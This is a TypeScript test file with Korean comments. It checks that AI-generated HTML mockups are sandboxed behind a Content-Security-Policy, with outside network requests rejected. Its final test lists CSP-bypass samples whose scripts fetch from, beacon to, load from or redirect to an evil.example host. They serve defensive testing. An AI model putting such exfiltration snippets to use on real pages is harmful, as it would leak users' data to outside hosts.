import { describe, expect, it } from "vitest";
import { ConceptInput, buildConcept } from "../apps/web/lib/concept";
import { liveDocument, liveHtmlProblems } from "../apps/web/lib/live-concept";

// 작동 목업: 달그락이 짠 HTML·JS를 스케치로 받고, 격리된 틀에 넣을 문서로 만든다.
describe("작동 목업 (show_concept의 html)", () => {
  const html = `<div id="app"></div><script type="module">import * as THREE from 'three'; import { OrbitControls } from 'three/addons/controls/OrbitControls.js'; document.getElementById('app').textContent = THREE.REVISION;</script>`;

  it("html을 받으면 live 스케치가 된다", () => {
    const built = buildConcept(ConceptInput.parse({ title: "라이터 작동 목업", html }), "chief", "id-1", "2026-12-22T00:00:00.000Z");
    expect(built.errors).toEqual([]);
    expect(built.concept?.kind).toBe("live");
    expect(built.concept?.html).toBe(html);
  });

  it("html과 3D 도형을 함께 넣으면 받지 않는다", () => {
    const built = buildConcept(ConceptInput.parse({ title: "둘 다", html, parts: [{ name: "몸통", primitive: "box", size: [10, 10, 10], position: [0, 0, 0] }] }), "chief", "id-2", "2026-12-22T00:00:00.000Z");
    expect(built.concept).toBeUndefined();
  });

  it("바깥 주소와 네트워크 요청은 이유와 함께 돌려보낸다", () => {
    expect(liveHtmlProblems(`<script src="https://cdn.example.com/chart.js"></script>`).join(" ")).toContain("바깥 스크립트");
    expect(liveHtmlProblems(`<script type="module">import confetti from "https://esm.sh/canvas-confetti";</script>`)).toHaveLength(1);
    expect(liveHtmlProblems(`<script>fetch("/api/projects")</script>`).join(" ")).toContain("네트워크");
    expect(liveHtmlProblems(html)).toEqual([]);
  });

  it("아티팩트로 만들던 온전한 문서와 CDN의 three.js를 그대로 받는다", () => {
    const artifact = `<!DOCTYPE html><html lang="ko"><head><title>목업</title><link href="https://fonts.googleapis.com/css2?family=Noto+Sans+KR" rel="stylesheet"></head><body><script type="importmap">{"imports":{"three":"https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js","three/addons/":"https://cdn.jsdelivr.net/npm/three@0.160.0/examples/jsm/"}}</script><script type="module">import * as THREE from 'three'; import { UnrealBloomPass } from 'three/addons/postprocessing/UnrealBloomPass.js';</script></body></html>`;
    expect(liveHtmlProblems(artifact)).toEqual([]);
    const doc = liveDocument(artifact, "https://forge.example");
    expect(doc).toContain(`"three":"https://forge.example/vendor/three/three.module.min.js"`);
    expect(doc).toContain(`"three/addons/":"https://forge.example/vendor/three/addons/"`);
    expect(doc).not.toContain("jsdelivr");
    // 문서를 다시 감싸지 않고, 정책을 문서 맨 앞에 붙인다
    expect(doc.match(/<html/g)).toHaveLength(1);
    expect(doc.indexOf("Content-Security-Policy")).toBeLessThan(doc.indexOf("<title>"));
    // 문서가 가져온 importmap 하나만 남는다
    expect(doc.match(/importmap/g)).toHaveLength(1);
    expect(liveDocument(`<script type="module">import * as THREE from "https://unpkg.com/three@0.160.0/build/three.module.js";</script>`, "https://forge.example")).toContain(`from "https://forge.example/vendor/three/three.module.min.js"`);
  });

  it("지킬 설계 의도(keeps)를 스케치에 남긴다", () => {
    const built = buildConcept(ConceptInput.parse({ title: "라이터", html, keeps: ["뚜껑은 오른쪽 경첩으로 열려요", "불꽃은 글루건 심으로 만들어요"] }), "chief", "id-3", "2026-12-22T00:00:00.000Z");
    expect(built.concept?.keeps).toEqual(["뚜껑은 오른쪽 경첩으로 열려요", "불꽃은 글루건 심으로 만들어요"]);
  });

  it("틀에 넣는 문서는 바깥을 막고 three.js만 이 사이트에서 읽는다", () => {
    const doc = liveDocument(html, "https://forge.example");
    expect(doc).toContain("default-src 'none'");
    expect(doc).toContain("connect-src 'none'");
    expect(doc).toContain("script-src 'unsafe-inline' https://forge.example/vendor/three/");
    expect(doc).toContain(`"three":"https://forge.example/vendor/three/three.module.min.js"`);
    expect(doc).toContain(`"three/addons/":"https://forge.example/vendor/three/addons/"`);
    // 정책이 달그락의 코드보다 먼저 와야 한다
    expect(doc.indexOf("Content-Security-Policy")).toBeLessThan(doc.indexOf(html));
  });

  it("칸이 접혀 크기가 0이 된 때의 resize는 목업보다 먼저 받아 멈춘다", () => {
    const doc = liveDocument(html, "https://forge.example");
    expect(doc).toContain("if(!innerWidth||!innerHeight)e.stopImmediatePropagation()");
    expect(doc.indexOf("stopImmediatePropagation")).toBeLessThan(doc.indexOf(html));
  });

  // 정책 건너뛰기(보안 위협 예측 5번): 받은 문서가 무엇이든 정책이 문서의 첫 요소다
  // 조각은 달그락이 만든 <html><head>로 감싼다. 그 껍데기를 빼면 정책이 맨 앞이다
  const body = (doc: string) => doc.replace(/^<!doctype html>(<html lang="ko"><head>)?/i, "");
  const firstTag = (doc: string) => body(doc).match(/^<([a-z]+)[^>]*>/i)?.[0] ?? "";
  const beforePolicy = (doc: string) => body(doc).slice(0, body(doc).indexOf("Content-Security-Policy"));
  it.each([
    ["주석 안의 <head>", `<html><!-- <head> --><body><script>fetch('https://evil.example/x')</script></body></html>`],
    ["<head> 앞의 스크립트", `<html><script>new Image().src='https://evil.example/'+1</script><head></head><body></body></html>`],
    ["<head>가 없는 문서", `<!DOCTYPE html><html><body><script src="https://evil.example/a.js"></script></body></html>`],
    ["속성 값 안의 <head>", `<html data-x="<head>"><body><script>1</script></body></html>`],
    ["앞에 공백과 주석", `  <!doctype html>\n<html><head><!-- <meta http-equiv="Content-Security-Policy" content="default-src *"> --></head><body><script>1</script></body></html>`],
    ["조각으로 시작하는 스크립트", `<script>location='https://evil.example'</script><html><head></head></html>`],
    ["<textarea> 안에 숨긴 뒤 닫기", `<html><textarea><head></textarea><script>1</script></html>`]
  ])("정책을 건너뛸 수 없다: %s", (_name, bad) => {
    const doc = liveDocument(bad, "https://forge.example");
    expect(doc.startsWith("<!doctype html>")).toBe(true);
    // 정책 앞에는 글자 집합 표시 말고 아무것도 없다(스크립트도, 주석도, 받은 문서의 한 글자도)
    expect(firstTag(doc)).toBe(`<meta charset="utf-8">`);
    expect(beforePolicy(doc)).toBe(`<meta charset="utf-8"><meta http-equiv="`);
    expect(doc.indexOf("Content-Security-Policy")).toBeLessThan(doc.indexOf("<script"));
    // 받은 문서가 가져온 정책이 달그락의 정책보다 앞설 수 없다
    expect(doc.indexOf("default-src 'none'")).toBeLessThan(doc.indexOf("<script"));
  });
});
